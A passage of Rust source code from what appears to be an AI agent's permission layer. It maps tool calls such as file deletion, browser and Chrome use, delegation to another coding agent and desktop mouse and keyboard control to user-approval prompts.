            }
            if ask {
                return need("delete", "Delete a file or folder", path);
            }
            None
        }
        "move_path" if ask => need(
            "delete",
            "Move or rename a file or folder",
            &format!("{} → {}", arg(args, "from"), arg(args, "to")),
        ),
        "pi_install" => need("install", "Install an agent tool", arg(args, "source")),
        // A motion block joins or leaves the user's library, which every project sees.
        "use_skill" if !arg(args, "save_block").trim().is_empty() => {
            need("motion-block", "Keep a motion block in your library", arg(args, "save_block"))
        }
        "use_skill" if !arg(args, "remove_block").trim().is_empty() => {
            need("motion-block", "Remove a motion block from your library", arg(args, "remove_block"))
        }
        // Pi runs its own commands with --approve, past these checks, so it asks below Full.
        "pi_run" => need("delegate", "Hand work to another coding agent", arg(args, "prompt")),
        "web_search" if ask => need("web", "Search the web", arg(args, "query")),
        // The user's own Chrome is its own kind: allowing the pane in a chat
        // does not allow their signed-in browser.
        "browser_open" if ask && crate::chrome::wanted(args) => {
            need("chrome", "Use your Chrome", arg(args, "url"))
        }
        "browser_open" if ask => need("browser", "Use the browser", arg(args, "url")),
        "browser_click" | "browser_type" | "browser_press" | "browser_drag" | "browser_sequence" if ask =>
        {
            let target = [arg(args, "text"), arg(args, "ref"), arg(args, "selector"), arg(args, "key"), arg(args, "path")]
                .into_iter()
                .find(|value| !value.is_empty())
                .unwrap_or("");
            if crate::chrome::wanted(args) {
                return need("chrome", "Use your Chrome", target);
            }
            need("browser", "Use the browser", target)
        }
        // The card names what will start: a program, a file or a link (ShellExecute).
        "desktop_launch" if ask => need("launch", "Open a program or file", arg(args, "target")),
        "desktop_move" | "desktop_click" | "desktop_drag" | "desktop_draw" | "desktop_scroll"
        | "desktop_type" | "desktop_keys" | "desktop_focus" | "desktop_sequence"
            if ask =>
        {
            let target = [arg(args, "text"), arg(args, "keys"), arg(args, "app"), arg(args, "title")]
                .into_iter()
                .find(|value| !value.is_empty())
                .unwrap_or("");
            need("desktop", "Use your mouse and keyboard", target)
        }
        _ => None,
    }
}

